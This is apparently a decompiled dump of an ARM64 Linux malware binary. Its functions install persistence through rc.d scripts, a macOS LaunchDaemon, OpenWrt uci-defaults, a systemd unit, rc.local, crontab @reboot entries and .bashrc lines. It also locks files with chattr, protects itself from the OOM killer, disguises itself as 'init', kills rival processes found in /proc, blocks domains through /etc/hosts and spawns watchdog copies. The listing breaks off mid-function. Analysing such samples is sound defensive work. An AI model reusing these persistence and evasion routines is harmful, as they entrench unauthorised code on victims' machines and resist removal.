  FUN_004467a0(auStack_2868,600,2,600,
               "#!/bin/sh\n. /etc/rc.subr\nname=\"network-dispatch\"\ncommand=\"%s\"\nload_rc_config $name\nrun_rc_command \"$1\"\n"
               ,pcVar6);
  FUN_00411b1c("/usr/local/etc/rc.d/network-dispatch",auStack_2868);
  FUN_00443620("/usr/local/etc/rc.d/network-dispatch",0x1ed);
  FUN_00411318("/Library/LaunchDaemons");
  FUN_004467a0(puVar7,800,2,800,
               "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n<plist version=\"1.0\">\n<dict>\n<key>Label</key><string>com.network.dispatch</string>\n<key>ProgramArguments</key><array><string>%s</string></array>\n<key>RunAtLoad</key><true/>\n<key>KeepAlive</key><true/>\n</dict>\n</plist>\n"
               ,pcVar6);
  FUN_00411b1c("/Library/LaunchDaemons/com.network.dispatch.plist",puVar7);
  FUN_004467a0(puVar7,400,2,400,
               "uci set network-dispatch.main=network-dispatch\nuci set network-dispatch.main.path=%s\nuci commit network-dispatch\n"
               ,pcVar6);
  FUN_00411b1c("/etc/uci-defaults/network-dispatch",puVar7);
  FUN_00443620("/etc/uci-defaults/network-dispatch",0x1ed);
  goto LAB_0041602c;
}

// ---- FUN_00416188 @ 00416188 ----

void FUN_00416188(void)

{
  uint uVar1;
  long lVar2;
  undefined8 local_28;
  undefined8 uStack_20;
  long local_18;
  
  local_18 = *(long *)PTR_DAT_0051fb38;
  uVar1 = FUN_0040e904(PTR_DAT_0051fb38,0);
  FUN_00445800(0xf,*(undefined8 *)(PTR_DAT_0051fc68 + (ulong)(uVar1 % 0xb + 0xf) * 8));
  local_28 = 0;
  uStack_20 = 0;
  FUN_00444420(4,&local_28);
  lVar2 = FUN_0042a620("/proc/self/oom_score_adj",&DAT_004d4a17);
  if (lVar2 != 0) {
    FUN_0042a640("-1000");
    FUN_00429f80(lVar2);
  }
  FUN_00444dc0(3);
  if (local_18 == *(long *)PTR_DAT_0051fb38) {
    FUN_00443ca0("/proc/self/exe",0,0);
    return;
  }
  FUN_00446880();
}

// ---- FUN_004162ac @ 004162ac ----

void FUN_004162ac(void)

{
  int iVar1;
  int iVar2;
  long lVar3;
  long lVar4;
  undefined8 local_48;
  undefined8 local_40;
  long local_38;
  
  local_38 = *(long *)PTR_DAT_0051fb38;
  iVar1 = FUN_00441480(PTR_DAT_0051fb38,0);
  if (iVar1 < 1 && iVar1 != -1) {
    FUN_004422c0();
    FUN_004419c0();
    FUN_00416250();
    FUN_00441a00();
    FUN_00416250();
    FUN_0040f804();
    FUN_00414148();
    iVar1 = FUN_00431ca0(&local_48,0,FUN_004115b4,0);
    if (iVar1 == 0) {
      FUN_00432ae0(local_48);
    }
    iVar1 = FUN_00431ca0(&local_40,0,FUN_00412e6c,0);
    if (iVar1 == 0) {
      FUN_00432ae0(local_40);
    }
    do {
      while (lVar3 = FUN_0044088c("/proc"), lVar3 == 0) {
        FUN_004422e0(1);
      }
      while (lVar4 = FUN_004409a0(lVar3), lVar4 != 0) {
        if (((((byte)(*(char *)(lVar4 + 0x13) - 0x31U) < 9) &&
             (iVar1 = FUN_0041e860(lVar4 + 0x13), 1 < iVar1)) &&
            (iVar2 = FUN_004419c0(), iVar2 != iVar1)) &&
           (((iVar2 = FUN_00441a00(), iVar2 != iVar1 && (iVar2 = FUN_0040e8c4(iVar1), iVar2 == 0))
            && (iVar2 = FUN_00412720(iVar1), iVar2 != 0)))) {
          FUN_00412ddc(iVar1);
          FUN_00412474(iVar1);
          FUN_00411bf4(iVar1);
        }
      }
      FUN_004406e0(lVar3);
      FUN_00413040();
      FUN_00445140(200000);
    } while( true );
  }
  if (local_38 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_38 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00416438 @ 00416438 ----

undefined8 FUN_00416438(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  long lVar4;
  long lVar5;
  ulong uVar6;
  undefined8 uVar7;
  ulong uVar8;
  undefined **ppuVar9;
  char local_2098 [64];
  undefined1 auStack_2058 [952];
  undefined8 local_1ca0;
  undefined1 auStack_1058 [4096];
  long local_58;
  
  local_1ca0 = 0;
  local_58 = *(long *)PTR_DAT_0051fb38;
  lVar4 = FUN_00443ae0("/proc/self/exe",auStack_2058,0xfff);
  if (0 < lVar4) {
    auStack_2058[lVar4] = 0;
    iVar1 = FUN_004419c0();
    iVar2 = FUN_004419a0();
    lVar4 = FUN_0044088c("/proc");
    if (lVar4 != 0) {
      while (lVar5 = FUN_004409a0(lVar4), lVar5 != 0) {
        if ((byte)(*(char *)(lVar5 + 0x13) - 0x31U) < 9) {
          uVar6 = FUN_0041e860(lVar5 + 0x13);
          uVar8 = uVar6 & 0xffffffff;
          if ((((1 < (int)uVar6 && iVar1 != (int)uVar6) &&
               (iVar3 = FUN_004122b8(uVar6,auStack_1058), iVar3 != 0)) &&
              (iVar3 = FUN_0043c380(auStack_1058,auStack_2058), iVar3 == 0)) &&
             ((iVar3 = FUN_00441980(uVar8), iVar3 != -1 && (iVar2 != iVar3)))) {
            FUN_0040fc5c(uVar8,local_2098,0x40);
            if (local_2098[0] == '\0') {
LAB_0041659c:
              iVar3 = 0xc;
              do {
                uVar6 = FUN_0041043c(uVar8);
                uVar8 = uVar6 & 0xffffffff;
                if (((int)uVar6 < 2) || (iVar3 = iVar3 + -1, iVar3 == 0)) {
                  uVar7 = 1;
                  goto LAB_004164ec;
                }
              } while (iVar1 != (int)uVar6);
            }
            else {
              iVar3 = FUN_0043c380(local_2098,"init");
              if (iVar3 != 0) {
                ppuVar9 = &PTR_s_docker_0051b4f0;
                do {
                  if (*ppuVar9 == (undefined *)0x0) goto LAB_0041659c;
                  ppuVar9 = ppuVar9 + 1;
                  iVar3 = FUN_0043c380(local_2098);
                } while (iVar3 != 0);
              }
            }
          }
        }
      }
      uVar7 = 0;
LAB_004164ec:
      FUN_004406e0(lVar4);
      goto LAB_00416494;
    }
  }
  uVar7 = 0;
LAB_00416494:
  if (local_58 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
  }
  return uVar7;
}

// ---- FUN_00416608 @ 00416608 ----

void FUN_00416608(void)

{
  int iVar1;
  int iVar2;
  long lVar3;
  ulong uVar4;
  undefined1 *puVar5;
  undefined **ppuVar6;
  undefined *puVar7;
  undefined1 auStack_2618 [72];
  ulong local_25d0;
  undefined1 auStack_25a8 [24];
  undefined1 auStack_2590 [24];
  undefined1 auStack_2578 [96];
  undefined1 auStack_2518 [512];
  undefined1 auStack_2318 [248];
  undefined8 local_2220;
  undefined1 auStack_2058 [4096];
  undefined1 auStack_1058 [4096];
  long local_58;
  
  local_2220 = 0;
  local_58 = *(long *)PTR_DAT_0051fb38;
  lVar3 = FUN_00443ae0("/proc/self/exe",auStack_2058,0xfff);
  if (0 < lVar3) {
    auStack_2058[lVar3] = 0;
    lVar3 = FUN_0043cec0(auStack_2058,&DAT_004d46ee);
    puVar5 = auStack_2058;
    if ((((lVar3 == 0) && (lVar3 = FUN_0043cec0(auStack_2058,&DAT_004d46e3), lVar3 == 0)) &&
        (lVar3 = FUN_0043cec0(auStack_2058,"/usr/local/"), lVar3 == 0)) &&
       (((lVar3 = FUN_0043cec0(auStack_2058,"/usr/lib/"), lVar3 == 0 &&
         (lVar3 = FUN_0043cec0(auStack_2058,"/lib/"), lVar3 == 0)) &&
        ((lVar3 = FUN_0043cec0(auStack_2058,"/sbin/"), lVar3 == 0 &&
         (lVar3 = FUN_0043cec0(auStack_2058,"/opt/"), lVar3 == 0)))))) {
      for (ppuVar6 = &PTR_s__usr_local_bin_0051b4b8; puVar7 = *ppuVar6, puVar7 != (undefined *)0x0;
          ppuVar6 = ppuVar6 + 1) {
        iVar1 = FUN_00443b80(puVar7,auStack_2618);
        if (((iVar1 != 0) || ((local_25d0 & 1) == 0)) &&
           (iVar1 = FUN_00443580(puVar7,2), iVar1 == 0)) {
          FUN_004131b0(auStack_25a8);
          FUN_004467a0(auStack_1058,0x1000,2,0x1000,"%s/%s",puVar7,auStack_25a8);
          iVar1 = FUN_00410f68(auStack_2058,auStack_1058);
          if (iVar1 != 0) {
            FUN_0041fec0(&DAT_0052a4f0,0x1000,"%s",auStack_1058);
            FUN_004131b0(auStack_2590);
            FUN_004467a0(auStack_2578,0x60,2,0x60,"%s.service",auStack_2590);
            FUN_004467a0(auStack_2518,0x200,2,0x200,"/etc/systemd/system/%s",auStack_2578);
            iVar1 = FUN_004467a0(auStack_2318,700,2,700,
                                 "[Unit]\nDescription=System Service\nAfter=network.target\n\n[Service]\nType=simple\nExecStart=%s\nRestart=always\nRestartSec=10\n\n[Install]\nWantedBy=multi-user.target\n"
                                 ,auStack_1058);
            FUN_0040f868(auStack_2518);
            uVar4 = FUN_00443920(auStack_2518,0x241,0x1a4);
            if (-1 < (int)uVar4) {
              FUN_00443dc0(uVar4,auStack_2318,(long)iVar1);
              FUN_00443680(uVar4 & 0xffffffff);
            }
            FUN_004111c0("systemctl","enable",auStack_2578);
            iVar1 = FUN_0040f4b4("/etc/rc.local",auStack_1058);
            if (iVar1 == 0) {
              FUN_0040f868("/etc/rc.local");
              iVar1 = FUN_00443920("/etc/rc.local",0x441,0x1ed);
              if (-1 < iVar1) {
                iVar2 = FUN_004467a0(auStack_2318,0x200,2,0x200,"\n%s &\n",auStack_1058);
                FUN_00443dc0(iVar1,auStack_2318,(long)iVar2);
                FUN_00443680(iVar1);
              }
              FUN_0040f90c("/etc/rc.local");
            }
            iVar1 = FUN_0040f4b4("/etc/crontab",auStack_1058);
            if (iVar1 == 0) {
              FUN_0040f868("/etc/crontab");
              iVar1 = FUN_00443920("/etc/crontab",0x441,0x1a4);
              if (-1 < iVar1) {
                iVar2 = FUN_004467a0(auStack_2318,0x200,2,0x200,"@reboot %s &\n",auStack_1058);
                FUN_00443dc0(iVar1,auStack_2318,(long)iVar2);
                FUN_00443680(iVar1);
              }
              FUN_0040f90c("/etc/crontab");
            }
            goto LAB_004169d8;
          }
        }
      }
      puVar5 = auStack_1058;
      for (ppuVar6 = &PTR_s__tmp_0051b4a0; puVar7 = *ppuVar6, puVar7 != (undefined *)0x0;
          ppuVar6 = ppuVar6 + 1) {
        iVar1 = FUN_00443b80(puVar7,auStack_2618);
        if (((iVar1 != 0) || ((local_25d0 & 1) == 0)) &&
           (iVar1 = FUN_00443580(puVar7,2), iVar1 == 0)) {
          FUN_004131b0(auStack_2318);
          FUN_004467a0(puVar5,0x1000,2,0x1000,"%s/.%s",puVar7,auStack_2318);
          iVar1 = FUN_00410f68(auStack_2058,puVar5);
          if (iVar1 != 0) goto LAB_0041679c;
        }
      }
    }
    else {
LAB_0041679c:
      FUN_0041fec0(&DAT_0052a4f0,0x1000,"%s",puVar5);
LAB_004169d8:
      FUN_00441a00();
      FUN_004121f0();
    }
  }
  if (local_58 - *(long *)PTR_DAT_0051fb38 == 0) {
    return;
  }
  FUN_00446880(PTR_DAT_0051fb38,0,local_58 - *(long *)PTR_DAT_0051fb38);
}

// ---- FUN_00416a30 @ 00416a30 ----

void FUN_00416a30(void)

{
  uint uVar1;
  char *pcVar2;
  bool bVar3;
  undefined4 *puVar4;
  uint uVar5;
  char cVar6;
  char cVar7;
  undefined1 uVar8;
  int iVar9;
  int iVar10;
  undefined4 uVar11;
  long lVar12;
  undefined1 *puVar13;
  long lVar14;
  undefined8 uVar15;
  ulong uVar16;
  long lVar17;
  char *in_x4;
  long *plVar18;
  int iVar19;
  undefined **ppuVar20;
  undefined8 *puVar21;
  undefined8 *puVar22;
  char *pcVar23;
  undefined1 *puVar24;
  undefined *local_20e8 [2];
  undefined *local_20d8;
  undefined8 uStack_20d0;
  char acStack_2068 [872];
  undefined8 local_1d00;
  undefined1 auStack_1068 [4096];
  long local_68;
  
  local_1d00 = 0;
  puVar24 = (undefined1 *)0x4ba000;
  local_68 = *(long *)PTR_DAT_0051fb38;
  lVar12 = FUN_00443ae0("/proc/self/exe",&DAT_0052b4f0,0xfff);
  if (0 < lVar12) {
    (&DAT_0052b4f0)[lVar12] = 0;
  }
  FUN_0041fec0(&DAT_0052a4f0,0x1000,"%s",&DAT_0052b4f0);
  iVar9 = FUN_00443920(&DAT_005284e8,0);
  if (iVar9 != -1) {
    for (plVar18 = (long *)PTR_DAT_0051fcb8; *plVar18 != 0; plVar18 = plVar18 + 1) {
      FUN_00443860(iVar9,0,0);
      lVar12 = *plVar18;
      iVar10 = thunk_FUN_00400290(lVar12);
      if (iVar10 < 0x1000) {
        FUN_00446700(auStack_1068,lVar12,(long)(iVar10 + 1),0x1000);
        puVar13 = (undefined1 *)FUN_0043c940(auStack_1068,0x2f);
        if ((puVar13 != (undefined1 *)0x0) && (puVar13 != auStack_1068)) {
          *puVar13 = 0;
          iVar10 = FUN_00443b40(auStack_1068,local_20e8);
          if ((iVar10 != 0) || (((uint)local_20d8 & 0xf000) != 0x4000)) {
            FUN_004438c0(auStack_1068,0x1ed);
          }
        }
      }
      FUN_0040f868(*plVar18);
      iVar10 = FUN_00443920(*plVar18,0x241,0x1ed);
      if (iVar10 != -1) {
        while (lVar12 = FUN_00443aa0(iVar9,acStack_2068,0x1000), 0 < lVar12) {
          lVar17 = 0;
          do {
            lVar14 = FUN_00443dc0(iVar10,acStack_2068 + lVar17,lVar12 - lVar17);
            if (lVar14 < 1) {
              bVar3 = false;
              goto LAB_00416cbc;
            }
            lVar17 = lVar17 + lVar14;
          } while (lVar17 < lVar12);
        }
        bVar3 = true;
LAB_00416cbc:
        FUN_00443680(iVar10);
        if (bVar3) {
          if (DAT_00525ed0 == 0) {
            DAT_00525ed0 = *plVar18;
          }
          FUN_0040f90c();
        }
      }
    }
    FUN_00443680(iVar9);
  }
  if (DAT_00525ed0 == 0) {
    DAT_00525ed0 = *(long *)PTR_DAT_0051fcb8;
  }
  FUN_00414f4c();
  FUN_00416608();
  if (DAT_00525ed0 != 0) {
    FUN_0041fec0(&DAT_005283e0,0x100,"%s");
    in_x4 = "\n[ -x %s ] && %s &\n";
    iVar9 = FUN_004467a0(auStack_1068,0x200,2,0x200,"\n[ -x %s ] && %s &\n",&DAT_005283e0);
    for (ppuVar20 = &PTR_s__root__bashrc_0051b7a0; *ppuVar20 != (undefined *)0x0;
        ppuVar20 = ppuVar20 + 1) {
      uVar16 = FUN_00443920(*ppuVar20,0x441,0x1a4);
      if ((int)uVar16 != -1) {
        FUN_00443dc0(uVar16,auStack_1068,(long)iVar9);
        FUN_00443680(uVar16 & 0xffffffff);
      }
    }
    local_20e8[1] = PTR_s__bin_chattr_005202a8;
    local_20e8[0] = PTR_s__usr_sbin_chattr_005202a0;
    local_20d8 = PTR_s__usr_bin_chattr_005202b0;
    uStack_20d0 = uRam00000000005202b8;
    ppuVar20 = local_20e8;
    do {
      pcVar23 = *ppuVar20;
      if (pcVar23 == (char *)0x0) {
        iVar9 = FUN_00443580("/bin/busybox",1);
        if (iVar9 != 0) goto LAB_00416d40;
        pcVar23 = "/bin/busybox";
        break;
      }
      ppuVar20 = ppuVar20 + 1;
      iVar9 = FUN_00443580(pcVar23,1);
    } while (iVar9 != 0);
    FUN_004132bc(pcVar23);
LAB_00416d40:
    if (DAT_005283e0 != '\0') {
      iVar9 = FUN_00441a00();
      iVar10 = FUN_00441480();
      if (iVar10 < 1 && iVar10 != -1) {
        FUN_004422c0();
        FUN_00445800(0xf,"init");
        iVar10 = 0;
        do {
          iVar19 = iVar10 + 1;
          FUN_00443680(iVar10);
          cVar6 = SBORROW4(iVar19,0x40);
          cVar7 = iVar10 + -0x3f < 0;
          uVar8 = iVar19 == 0x40;
          iVar10 = iVar19;
        } while (!(bool)uVar8);
        do {
          do {
            iVar19 = iVar9;
            FUN_004422e0(0x3c);
            iVar10 = FUN_0041e740(iVar19,0);
            iVar9 = iVar19;
          } while (iVar10 == 0);
          iVar9 = FUN_00443580(&DAT_005283e0,1);
          if (iVar9 == 0) {
            iVar9 = FUN_00441480();
            cVar7 = iVar9 < 0;
            uVar8 = iVar9 == 0;
            cVar6 = '\0';
            if (iVar9 == 0) {
              local_20e8[0] = &DAT_005283e0;
              local_20e8[1] = (undefined *)0x0;
              FUN_00440f20(&DAT_005283e0,local_20e8);
              uVar15 = 1;
              goto LAB_00416dd8;
            }
          }
          else {
            uVar15 = 0;
LAB_00416dd8:
            iVar9 = FUN_00440ac0(uVar15);
          }
          if ((bool)uVar8 || cVar7 != cVar6) {
            iVar9 = iVar19;
          }
        } while( true );
      }
    }
  }
  uVar16 = FUN_0042a620("/etc/hosts","a");
  if (uVar16 == 0) goto LAB_00416e28;
  pcVar23 = "0.0.0.0 %s\n0.0.0.0 www.%s\n";
  puVar21 = (undefined8 *)PTR_DAT_0051ff50;
  do {
    puVar22 = puVar21 + 1;
    in_x4 = (char *)*puVar21;
    if (in_x4 == (char *)0x0) {
      FUN_00429f80(uVar16);
LAB_00416e28:
      uVar5 = DAT_0052c4f0;
      puVar22 = (undefined8 *)(ulong)DAT_0052c4f0;
      FUN_0041144c();
      puVar4 = DAT_005294e8;
      if (DAT_005294e8 == (undefined4 *)0x0) {
LAB_00416f38:
        DAT_005284e0 = 1;
        if (local_68 - *(long *)PTR_DAT_0051fb38 == 0) {
          return;
        }
        FUN_00446880(1,PTR_DAT_0051fb38,0,local_68 - *(long *)PTR_DAT_0051fb38);
      }
      uVar11 = FUN_004419c0();
      *puVar4 = uVar11;
      puVar4[7] = 1;
      pcVar23 = acStack_2068;
      lVar12 = FUN_00443ae0(puVar24 + 0xb5b,pcVar23,0xfff);
      if (lVar12 < 1) goto LAB_00416f38;
      pcVar23[lVar12] = '\0';
      puVar24 = auStack_1068;
      FUN_0041fec0(puVar24,0x1000,"%s",&DAT_0052b4f0);
      iVar9 = FUN_00443580(puVar24,1);
      if (iVar9 != 0) {
        pcVar2 = &DAT_0052a4f0;
        if (DAT_0052a4f0 == '\0') {
          pcVar2 = pcVar23;
        }
        FUN_0041fec0(puVar24,0x1000,"%s",pcVar2);
      }
      uVar16 = 0;
      while (iVar9 = FUN_00441480(), iVar9 != 0) {
        if (0 < iVar9) {
          DAT_005294e8[(long)(int)uVar16 + 1] = iVar9;
        }
        uVar1 = (int)uVar16 + 1;
        uVar16 = (ulong)uVar1;
        if (uVar1 == 6) {
          if (uVar5 != 0) {
            FUN_00446640(*(undefined8 *)PTR_PTR_0051fe98,2,"[SWARM] %d watchdogs spawned\n",6);
          }
          goto LAB_00416f38;
        }
      }
      FUN_004133dc(uVar16,pcVar23,puVar24,puVar22);
    }
    FUN_00446640(uVar16,2,pcVar23,in_x4);
    puVar21 = puVar22;
  } while( true );
}

// ---- FUN_0041f620 @ 0041f620 ----

void FUN_0041f620(undefined8 param_1)

{
  long lVar1;
  int iVar2;
  int iVar3;
  undefined4 local_3a8;
  int local_3a4;
  undefined8 *local_3a0;
  undefined8 *puStack_398;
  int local_390;
  undefined4 uStack_38c;
  code *local_380;
  undefined8 **local_378;
  undefined *local_360;
  undefined *local_358;
  undefined *local_350;
  undefined8 uStack_348;
  undefined8 local_340;
  undefined1 auStack_330 [128];
  ulong local_2b0 [16];
  undefined8 local_230;
  ulong local_228 [16];
  undefined4 local_1a8;
  undefined1 auStack_198 [336];
  long local_48;
  
  local_48 = *(long *)PTR_DAT_0051fb38;
  local_3a8 = 0xffffffff;
  local_230 = 1;
  local_228[0] = 0;
  local_1a8 = 0;
  iVar2 = FUN_004b0730(0,1,&DAT_0052f898);
  if (iVar2 != 0) {
    FUN_00431100(&DAT_0052f898);
  }
  if (DAT_0052f89c == 0) {
    DAT_0052f89c = DAT_0052f89c + 1;
    FUN_0041e440(2,&local_230,&DAT_0052f8a0);
    FUN_0041e440(3,&local_230,&DAT_0052f938);
    iVar2 = FUN_004b09a0(0,&DAT_0052f898);
  }
  else {
    DAT_0052f89c = DAT_0052f89c + 1;
    iVar2 = FUN_004b09a0(0,&DAT_0052f898);
  }
  if (1 < iVar2) {
    FUN_00431204(&DAT_0052f898);
  }
  local_228[0] = local_228[0] | 0x10000;
  FUN_0041e6e0(0,local_228,auStack_330);
  local_2b0[0] = (ulong)(DAT_0052f8a0 != 1) << 1;
  if (DAT_0052f938 != 1) {
    local_2b0[0] = local_2b0[0] | 4;
  }
  FUN_004423c0(auStack_198);
  FUN_004424a0(auStack_198,auStack_330);
  FUN_00442400(auStack_198,local_2b0);
  FUN_00442460(auStack_198,0xc);
  local_340 = 0;
  local_360 = &DAT_004d8fc0;
  local_358 = &DAT_004d8fc8;
  local_350 = &DAT_004d8fd0;
  uStack_348 = param_1;
  iVar2 = FUN_00442380(&local_3a4,"/bin/sh",0,auStack_198,&local_360,*(undefined8 *)PTR_DAT_0051fc60
                      );
  FUN_004423a0(auStack_198);
  if (iVar2 == 0) {
    lVar1 = tpidr_el0;
    local_3a0 = &DAT_0052f938;
    puStack_398 = &DAT_0052f8a0;
    local_390 = local_3a4;
    uStack_38c = 0;
    local_378 = &local_3a0;
    local_380 = FUN_0041f964;
    FUN_00430fa0(&local_380);
    do {
      iVar3 = FUN_00443560(local_3a4,&local_3a8,0);
      if (iVar3 != -1) break;
    } while (*(int *)(lVar1 + 0x50) == 4);
    if (local_3a4 != iVar3) {
      local_3a8 = 0xffffffff;
    }
    FUN_00431028(&local_380);
    iVar3 = FUN_004b0730(0,1,&DAT_0052f898);
  }
  else {
    local_3a8 = 0x7f00;
    if (iVar2 - 0xbU < 2) {
      local_3a8 = 0xffffffff;
    }
    iVar3 = FUN_004b0730(0,1,&DAT_0052f898);
  }
  if (iVar3 != 0) {
    FUN_00431100(&DAT_0052f898);
  }
  DAT_0052f89c = DAT_0052f89c + -1;
  if (DAT_0052f89c == 0) {
    FUN_0041e440(2,&DAT_0052f8a0,0);
    FUN_0041e440(3,&DAT_0052f938,0);
    iVar3 = FUN_004b09a0(0,&DAT_0052f898);
  }
  else {
    iVar3 = FUN_004b09a0(0,&DAT_0052f898);
  }
  if (1 < iVar3) {
    FUN_00431204(&DAT_0052f898);
  }
  FUN_0041e6e0(2,auStack_330,0);
  if (iVar2 != 0) {
    lVar1 = tpidr_el0;
    *(int *)(lVar1 + 0x50) = iVar2;
  }
  if (local_48 - *(long *)PTR_DAT_0051fb38 != 0) {
    FUN_00446880(local_3a8,PTR_DAT_0051fb38,0,local_48 - *(long *)PTR_DAT_0051fb38);
  }
  return;
}

// ---- FUN_00420000 @ 00420000 ----
ulong FUN_00420000(undefined1 (*param_1) [16],undefined1 (*param_2) [16],undefined1 (*param_3) [16],
                  uint param_4)

{
  byte bVar1;
  ushort uVar2;
  ulong uVar3;
  ulong uVar4;
  undefined1 auVar5 [16];
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined8 uVar8;
  undefined **ppuVar9;
  ulong *puVar10;
  undefined1 *puVar11;
  undefined1 *puVar12;
  bool bVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  uint uVar17;
  undefined4 uVar18;
  int iVar19;
  byte *pbVar20;
  ulong uVar21;
  undefined8 uVar22;
  undefined1 (*pauVar23) [16];
  long *plVar24;
  ulong uVar25;
  ulong uVar26;
  undefined1 (*pauVar27) [16];
  long lVar28;
  ulong uVar29;
  long *plVar30;
  undefined8 *puVar31;
  long lVar32;
  long lVar33;
  bool bVar34;
  undefined1 (*pauVar35) [16];
  undefined *puVar36;
  byte bVar37;
  undefined1 uVar38;
  undefined2 uVar39;
  undefined4 uVar40;
  undefined1 (*pauVar41) [16];
  ulong uVar42;
  byte *pbVar43;
  uint uVar44;
  int iVar45;
  undefined1 (*pauVar46) [16];
  uint uVar47;
  ulong uVar48;
  undefined4 *puVar49;
  int iVar50;
  long lVar51;
  byte *pbVar52;
  undefined1 (*pauVar53) [16];
  ulong uVar54;
  byte *pbVar55;
  undefined1 (*pauVar56) [16];
  undefined1 (*pauVar57) [16];
  undefined1 (*pauVar58) [16];
  undefined1 (*pauVar59) [16];
  uint uVar60;
  undefined4 extraout_s0;
  undefined4 extraout_var;
  undefined8 extraout_var_00;
  undefined1 auVar61 [16];
  undefined1 auStack_7a0 [24];
  long local_788;
  undefined1 (*local_780) [16];
  undefined1 (*local_778) [16];
  undefined1 (*local_770) [16];
  undefined1 (*local_768) [16];
  undefined1 (*local_760) [16];
  uint local_758;
  undefined *local_750;
  undefined1 (*local_748) [16];
  undefined8 local_740;
  undefined1 (*local_738) [16];
  undefined1 (*local_730) [16];
  undefined8 local_728;
  undefined1 (*local_720) [16];
  ulong *local_718;
  undefined1 (*local_710) [16];
  undefined1 (*local_708) [16];
  undefined1 (*local_700) [16];
  undefined8 local_6f8;
  undefined8 local_6f0;
  ulong uStack_6e8;
  undefined1 (*local_6e0) [16];
  int local_6d4;
  undefined1 (*local_6d0) [16];
  ulong uStack_6c8;
  undefined8 local_6c0;
  undefined8 uStack_6b8;
  undefined1 (*local_6b0) [16];
  undefined8 local_6a8;
  undefined1 (*local_6a0) [16];
  undefined1 (*local_698) [16];
  undefined1 (*local_688) [16];
  long *local_680;
  long lStack_678;
  undefined1 local_670 [16];
  undefined *local_660;
  undefined1 (*local_658) [16];
  undefined1 local_640 [16];
  undefined1 local_630 [16];
  undefined8 local_620;
  undefined1 local_618 [8];
  undefined8 local_610 [10];
  undefined1 local_5c0 [16];
  undefined1 local_5b0 [16];
  undefined1 auStack_5a0 [16];
  undefined1 local_590 [16];
  undefined1 auStack_580 [16];
  undefined1 local_570 [170];
  undefined1 auStack_4c6 [17];
  undefined1 auStack_4b5 [21];
  undefined1 (*local_4a0) [16];
  undefined1 (*local_498) [16];
  undefined1 (*local_490) [16];
  long local_488;
  undefined1 local_480 [224];
  undefined8 local_3a0;
  undefined1 local_78 [16];
  long local_68;
  
  puVar11 = auStack_7a0;
  local_3a0 = 0;
  pauVar53 = (undefined1 (*) [16])tpidr_el0;
  local_68 = *(long *)PTR_DAT_0051fb38;
  pauVar46 = *(undefined1 (**) [16])((long)pauVar53[2] + 8);
  local_750 = *(undefined **)*pauVar46;
  local_488 = 0x400;
  lStack_678 = *(long *)(*param_3 + 8);
  local_680 = *(long **)*param_3;
  local_670 = param_3[1];
  local_758 = param_4;
  local_710 = param_3;
  local_490 = (undefined1 (*) [16])local_480;
  if (*(int *)param_1[0xc] == 0) {
    *(undefined4 *)param_1[0xc] = 0xffffffff;
LAB_004200a4:
    if ((*(uint *)*param_1 >> 2 & 1) == 0) {
      if (param_2 != (undefined1 (*) [16])0x0) {
        local_748 = *(undefined1 (**) [16])(*(undefined **)((long)*pauVar46 + 8) + 0x38);
        local_6a0 = *(undefined1 (**) [16])(*(undefined **)((long)*pauVar46 + 8) + 0x40);
        if ((*local_6a0)[0] == 0) {
          local_6a0 = (undefined1 (*) [16])0x0;
        }
        local_660 = PTR_FUN_0051fb98;
        local_6c0 = pauVar53;
        local_6b0 = param_2;
        local_6a8 = pauVar46;
        local_698 = param_1;
        local_658 = param_1;
        FUN_00430fa0((undefined1 (*) [16])&local_660);
        pauVar59 = local_6a0;
        pauVar53 = local_6a8;
        pauVar46 = local_698;
        if ((*(uint *)*local_698 >> 0xf & 1) == 0) {
          pauVar23 = local_6c0 + -0x72;
          puVar49 = *(undefined4 **)((long)local_698[8] + 8);
          if ((*PTR_DAT_0051fb58 == '\0') ||
             (*(undefined1 (**) [16])(puVar49 + 2) != (undefined1 (*) [16])0x0)) {
            if (pauVar23 == *(undefined1 (**) [16])(puVar49 + 2)) {
              puVar49[1] = puVar49[1] + 1;
            }
            else {
              local_6a8 = local_698;
              local_6a0 = pauVar53;
              local_698 = pauVar59;
              iVar16 = FUN_004b0730(0,1,puVar49);
              if (iVar16 != 0) {
                FUN_00431100(puVar49);
              }
              *(undefined1 (**) [16])(*(undefined **)((long)local_6a8[8] + 8) + 8) = pauVar23;
              pauVar59 = local_698;
              pauVar53 = local_6a0;
              pauVar46 = local_6a8;
            }
          }
          else {
            *puVar49 = 1;
            *(undefined1 (**) [16])(puVar49 + 2) = pauVar23;
          }
        }
        local_620 = 0;
        uVar14 = (uint)(byte)(*local_6b0)[0];
        if ((*local_6b0)[0] != 0) {
          uVar15 = 0;
          local_6a8 = (undefined1 (*) [16])((ulong)local_6a8._4_4_ << 0x20);
          uVar47 = 0;
          local_6d0 = (undefined1 (*) [16])0x0;
          local_730 = (undefined1 (*) [16])0x0;
          local_738 = (undefined1 (*) [16])0x0;
          local_718 = (ulong *)0x0;
          local_708 = (undefined1 (*) [16])0x0;
          local_6d4 = 0;
          pauVar23 = (undefined1 (*) [16])0x0;
          pauVar27 = local_6b0;
          local_6e0 = pauVar59;
          local_6b0 = local_6c0;
          local_6a0 = (undefined1 (*) [16])local_480;
          local_698 = (undefined1 (*) [16])&local_660;
LAB_004201bc:
          pauVar59 = (undefined1 (*) [16])((long)*pauVar23 + 1);
          if (uVar14 >> 7 != 0) {
            local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar47);
            local_6f0 = pauVar53;
            uVar22 = thunk_FUN_00400290(pauVar27);
            iVar16 = FUN_0043eb40(pauVar27,uVar22,&local_620);
            pauVar53 = local_6f0;
            uVar47 = (uint)local_6c0;
            if (iVar16 < 1) goto LAB_004201c8;
            if ((uint)local_6c0 != 0xffffffff) {
              pbVar43 = *(undefined **)((long)*pauVar46 + 8);
              pauVar41 = (undefined1 (*) [16])((long)*pauVar27 + (ulong)(iVar16 - 1) + 1);
              pauVar23 = pauVar27;
              if (*(byte **)pauVar46[1] <= pbVar43) goto LAB_004204ec;
              do {
